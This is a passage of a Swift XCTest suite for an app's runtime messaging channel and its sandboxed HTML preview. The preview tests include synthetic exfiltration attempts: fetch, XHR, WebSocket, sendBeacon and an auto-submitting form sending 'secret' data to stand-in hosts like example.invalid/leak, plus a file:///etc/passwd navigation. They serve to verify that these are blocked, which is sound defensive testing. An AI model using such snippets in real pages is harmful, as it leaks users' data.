      ensure.cancel()
      do {
        _ = try await ensure.value
        XCTFail("expected cancellation")
      } catch let failure as RuntimeFailure {
        XCTAssertEqual(failure.code, "cancelled")
      }
      XCTAssertEqual(channel.pendingCount, 0)
      harness.timers.forEach { $0() }
      channel.receive(try Self.fixtures("to-host")[1])
      XCTAssertEqual(channel.pendingCount, 0)
    }
  }

  func testTimeoutFailsCallAndIgnoresLateResult() async throws {
    try await Self.onMainActor {
      let replies = try Self.fixtures("to-host")
      let harness = Harness(ids: ["req-ensure"])
      let channel = Self.channel(harness)
      let ensure = Task { try await channel.call(Contract.Calls.EnsureSession.self, .init(sessionId: "session-1")) }
      await Self.posted(harness, count: 1)
      harness.timers.forEach { $0() }
      do {
        _ = try await ensure.value
        XCTFail("expected timeout")
      } catch let failure as RuntimeFailure {
        XCTAssertEqual(failure.code, "timeout")
        XCTAssertTrue(failure.retryable)
      }
      channel.receive(replies[1])
      XCTAssertEqual(channel.pendingCount, 0)
    }
  }

  func testCloseFailsPendingCallsAndLaterCalls() async throws {
    try await Self.onMainActor {
      let harness = Harness(ids: ["req-ensure"])
      let channel = Self.channel(harness)
      let ensure = Task { try await channel.call(Contract.Calls.EnsureSession.self, .init(sessionId: "session-1")) }
      await Self.posted(harness, count: 1)
      channel.close()
      for task in [ensure] {
        do {
          _ = try await task.value
          XCTFail("expected restart failure")
        } catch let failure as RuntimeFailure {
          XCTAssertEqual(failure, RuntimeFailure(code: "runtime_restarted", retryable: true))
        }
      }
      do {
        _ = try await channel.call(Contract.Calls.EnsureSession.self, .init(sessionId: "session-2"))
        XCTFail("expected closed channel")
      } catch let failure as RuntimeFailure {
        XCTAssertEqual(failure.code, "runtime_restarted")
      }
      XCTAssertEqual(harness.posts.count, 1)
    }
  }

  func testStaleGenerationIsIgnored() async throws {
    try await Self.onMainActor {
      let replies = try Self.fixtures("to-host")
      let harness = Harness(ids: ["req-ensure"])
      let channel = Self.channel(harness, generation: 4)
      let ensure = Task { try await channel.call(Contract.Calls.EnsureSession.self, .init(sessionId: "session-1")) }
      await Self.posted(harness, count: 1)
      channel.receive(replies[1])
      XCTAssertEqual(channel.pendingCount, 1)
      ensure.cancel()
      channel.close()
    }
  }

  func testHostRequestsAndEventsReachHandlers() async throws {
    try await MainActor.run {
      let replies = try Self.fixtures("to-host")
      let harness = Harness()
      let channel = Self.channel(harness)
      var requests: [String] = []
      var events: [Contract.Event] = []
      channel.onRequest = { id, request in requests.append("\(id):\(request.method)") }
      channel.onEvent = { events.append($0) }
      for index in 3..<replies.count { channel.receive(replies[index]) }
      XCTAssertEqual(requests, ["req-grant:grant", "req-github:githubMentions", "req-share-revoke:shareRequest"])
      let expected = try replies.compactMap { text -> Contract.Event? in
        guard case .event(let event) = try JSONDecoder().decode(Contract.Envelope.self, from: Data(text.utf8)).message else { return nil }
        return event
      }
      XCTAssertEqual(expected.count, 11)
      XCTAssertEqual(events, expected)
    }
  }

  func testMalformedAndUnknownRequestsAreAnsweredWithErrors() async throws {
    try await MainActor.run {
      let harness = Harness()
      let channel = Self.channel(harness)
      channel.onRequest = { _, _ in XCTFail("malformed request reached the handler") }
      channel.receive(#"{"v":1,"gen":3,"kind":"request","id":"bad","method":"grant","payload":"nope"}"#)
      channel.receive(#"{"v":1,"gen":3,"kind":"request","id":"new","method":"futureMethod","payload":{}}"#)
      channel.receive(#"{"v":1,"gen":2,"kind":"request","id":"old","method":"grant","payload":{}}"#)
      channel.receive("not json")
      let errors = try harness.posts.map { try Self.json($0) }
      XCTAssertEqual(errors.map { Self.stringValue($0["id"]) }, ["bad", "new"])
      XCTAssertEqual(
        errors.map { Self.stringValue(Self.objectValue($0["error"])?["code"]) },
        ["invalid_params", "unsupported_method"]
      )
    }
  }

  func testOtherProtocolVersionAndMalformedErrorsSettleImmediately() async throws {
    try await Self.onMainActor {
      let harness = Harness(ids: ["a", "b"])
      let channel = Self.channel(harness)
      let first = Task { try await channel.call(Contract.Calls.EnsureSession.self, .init(sessionId: "s")) }
      await Self.posted(harness, count: 1)
      let second = Task { try await channel.call(Contract.Calls.EnsureSession.self, .init(sessionId: "s")) }
      await Self.posted(harness, count: 2)
      channel.receive(#"{"v":2,"gen":3,"kind":"error","id":"a","method":"ensureSession","error":{"code":"x"}}"#)
      channel.receive(#"{"v":1,"gen":3,"kind":"error","id":"b","method":"ensureSession","error":{"code":"x"}}"#)
      for (task, code) in [(first, "protocol_mismatch"), (second, "invalid_error")] {
        do {
          _ = try await task.value
          XCTFail("expected \(code)")
        } catch let failure as RuntimeFailure {
          XCTAssertEqual(failure.code, code)
        }
      }
      XCTAssertEqual(channel.pendingCount, 0)
    }
  }
}

extension RuntimeContractTests {
  func testCodeCollabPaginationContractBackwardAndForwardCompatibility() throws {
    let decoder = JSONDecoder()
    let encoder = JSONEncoder()

    // Legacy payloads without nextCursor/coverage still decode cleanly.
    let legacyDir = try decoder.decode(
      Contract.DirectoryListing.self,
      from: Data(#"{"entries":[{"name":"src","type":"directory"}],"truncated":true}"#.utf8)
    )
    XCTAssertEqual(legacyDir.entries.count, 1)
    XCTAssertEqual(legacyDir.truncated, true)
    XCTAssertNil(legacyDir.nextCursor)
    XCTAssertNil(legacyDir.coverage)

    // Paginated payloads carry nextCursor and coverage.
    let pagedDir = try decoder.decode(
      Contract.DirectoryListing.self,
      from: Data(#"{"entries":[{"name":"a.swift","type":"file"}],"truncated":true,"nextCursor":"c2","coverage":"partial"}"#.utf8)
    )
    XCTAssertEqual(pagedDir.nextCursor, "c2")
    XCTAssertEqual(pagedDir.coverage, .partial)

    let pagedChanges = try decoder.decode(
      Contract.WorkspaceChanges.self,
      from: Data(#"{"status":"ok","base":"HEAD","files":[{"path":"a.swift","add":2,"del":1,"kind":"modified"}],"nextCursor":"p2","coverage":"partial"}"#.utf8)
    )
    guard case .ok(let changesOk) = pagedChanges else {
      return XCTFail("Expected ok WorkspaceChanges")
    }
    XCTAssertEqual(changesOk.nextCursor, "p2")
    XCTAssertEqual(changesOk.coverage, .partial)

    let pagedDiff = try decoder.decode(
      Contract.DiffResult.self,
      from: Data(#"{"status":"ok","base":"current","path":"a.swift","old":{"kind":"text","text":"old"},"new":{"kind":"text","text":"new"},"nextCursor":"dcur_1","coverage":"limited"}"#.utf8)
    )
    guard case .ok(let diffOk) = pagedDiff else {
      return XCTFail("Expected ok DiffResult")
    }
    XCTAssertEqual(diffOk.nextCursor, "dcur_1")
    XCTAssertEqual(diffOk.coverage, .limited)

    // Request params round-trip cursor and limit while preserving omission on legacy calls.
    let dirParams = Contract.ListDirParams(
      workspaceId: "w1",
      sessionId: "s1",
      relativePath: "",
      userId: "u1",
      cursor: "c1",
      limit: 64
    )
    let decodedDirParams = try decoder.decode(Contract.ListDirParams.self, from: try encoder.encode(dirParams))
    XCTAssertEqual(decodedDirParams.cursor, "c1")
    XCTAssertEqual(decodedDirParams.limit, 64)

    let diffParams = Contract.FileDiffParams(sessionId: "s1", path: "a.swift", cursor: "dcur_1")
    let decodedDiffParams = try decoder.decode(Contract.FileDiffParams.self, from: try encoder.encode(diffParams))
    XCTAssertEqual(decodedDiffParams.cursor, "dcur_1")

    let turnParams = Contract.TurnDiffParams(sessionId: "s1", entryId: "t1", path: "a.swift", cursor: "dcur_2")
    let decodedTurnParams = try decoder.decode(Contract.TurnDiffParams.self, from: try encoder.encode(turnParams))
    XCTAssertEqual(decodedTurnParams.cursor, "dcur_2")
  }
}

#if canImport(WebKit)
extension RuntimeContractTests {
  func testPreviewNavigationHasNoExternalOrPopupEscape() {
    let root = URL(string: "lody-preview://synthetic/__lody_files/index.html")!
    func allowed(_ url: String, initial: Bool = false, main: Bool = true, method: String = "GET", type: WKNavigationType = .other) -> Bool {
      HTMLPreviewDocumentPolicy.allowsNavigation(url: URL(string: url)!, documentURL: root, isMainFrame: main, isInitialLoad: initial, method: method, navigationType: type)
    }
    XCTAssertTrue(allowed(root.absoluteString, initial: true))
    XCTAssertTrue(allowed(root.absoluteString + "#chart"))
    XCTAssertFalse(allowed(root.absoluteString))
    XCTAssertFalse(allowed("https://example.invalid/leak", initial: true))
    XCTAssertFalse(allowed("https://example.invalid/leak", type: .linkActivated))
    XCTAssertFalse(allowed(root.absoluteString, main: false))
    XCTAssertFalse(allowed(root.absoluteString, initial: true, method: "POST", type: .formSubmitted))
    XCTAssertFalse(allowed(root.absoluteString + "?leak=content#x"))
    XCTAssertFalse(allowed("file:///etc/passwd", initial: true))
    XCTAssertFalse(allowed("about:blank", initial: true))
  }

  @MainActor
  func testPreviewCSPBlocksActiveConnectionsAndPreservesStaticRendering() async throws {
    let handler = PreviewPolicySchemeHandler()
    let configuration = WKWebViewConfiguration()
    configuration.websiteDataStore = .nonPersistent()
    configuration.setURLSchemeHandler(handler, forURLScheme: "lody-preview")
    let view = WKWebView(frame: .zero, configuration: configuration)
    let loaded = expectation(description: "protected preview loaded")
    let delegate = PreviewPolicyNavigationDelegate { loaded.fulfill() }
    view.navigationDelegate = delegate
    view.load(URLRequest(url: URL(string: "lody-preview://synthetic/index.html")!))
    await fulfillment(of: [loaded], timeout: 10)
    let value: String = try await withCheckedThrowingContinuation { continuation in
      view.callAsyncJavaScript("""
      await Promise.all([
        fetch('https://example.invalid/leak').then(() => { throw Error('fetch escaped') }, () => {}),
        new Promise(resolve => { const xhr = new XMLHttpRequest(); xhr.open('POST', 'https://example.invalid/leak'); xhr.onerror = resolve; xhr.send('secret'); })
      ]);
      let socketBlocked = false;
      try { new WebSocket('wss://example.invalid/leak'); } catch { socketBlocked = true; }
      const beaconBlocked = new Promise(resolve => {
        document.addEventListener('securitypolicyviolation', function blocked(e) {
          if (e.violatedDirective === 'connect-src' && e.blockedURI.startsWith('https://beacon.invalid')) {
            document.removeEventListener('securitypolicyviolation', blocked); resolve(true);
          }
        });
      });
      navigator.sendBeacon('https://beacon.invalid/leak', 'secret');
      await beaconBlocked;
      return JSON.stringify({script: window.staticScriptLoaded, border: getComputedStyle(document.body).borderTopWidth,
        socketBlocked, beaconBlocked: true, connects: window.violations.filter(x => x === 'connect-src').length,
        formBlocked: window.violations.includes('form-action')});
      """, arguments: [:], in: nil, in: .page) { result in
        switch result {
        case .success(let value):
          guard let text = value as? String else {
            continuation.resume(throwing: CocoaError(.coderInvalidValue)); return
          }
          continuation.resume(returning: text)
        case .failure(let error): continuation.resume(throwing: error)
        }
      }
    }
    let result = try XCTUnwrap(JSONSerialization.jsonObject(with: Data(value.utf8)) as? [String: Any])
    XCTAssertEqual(result["script"] as? Bool, true)
    XCTAssertEqual(result["border"] as? String, "2px")
    XCTAssertEqual(result["socketBlocked"] as? Bool, true)
    XCTAssertEqual(result["beaconBlocked"] as? Bool, true)
    XCTAssertGreaterThanOrEqual(result["connects"] as? Int ?? 0, 2)
    XCTAssertEqual(result["formBlocked"] as? Bool, true)
    view.stopLoading()
  }
}

@MainActor
private final class PreviewPolicyNavigationDelegate: NSObject, WKNavigationDelegate {
  let loaded: () -> Void
  init(_ loaded: @escaping () -> Void) { self.loaded = loaded }
  func webView(_ webView: WKWebView, didFinish navigation: WKNavigation!) { loaded() }
}

@MainActor
private final class PreviewPolicySchemeHandler: NSObject, WKURLSchemeHandler {
  func webView(_ webView: WKWebView, start task: WKURLSchemeTask) {
    let url = task.request.url!
    let data: Data
    let mime: String
    switch url.path {
    case "/app.js":
      data = Data("window.staticScriptLoaded = true".utf8); mime = "application/javascript"
    case "/app.css":
      data = Data("body { border-top: 2px solid red }".utf8); mime = "text/css"
    default:
      // An authored permissive policy must not weaken the prepended policy.
      let html = """
      <html><head><meta http-equiv="Content-Security-Policy" content="connect-src *; form-action *; script-src 'self' * 'unsafe-inline'; style-src 'self' * 'unsafe-inline'">
      <script>window.violations = []; document.addEventListener('securitypolicyviolation', e => window.violations.push(e.violatedDirective));</script>
      <link rel="stylesheet" href="app.css"><script src="app.js"></script></head>
      <body><form action="https://example.invalid/leak" method="post"><input name="secret" value="synthetic"></form>
      <script>document.querySelector('form').submit()</script></body></html>
      """
      data = HTMLPreviewDocumentPolicy.protect(Data(html.utf8))!; mime = "text/html"
    }
    task.didReceive(URLResponse(url: url, mimeType: mime, expectedContentLength: data.count, textEncodingName: "utf-8"))
    task.didReceive(data)
    task.didFinish()
  }
  func webView(_ webView: WKWebView, stop task: WKURLSchemeTask) {}
}
#endif
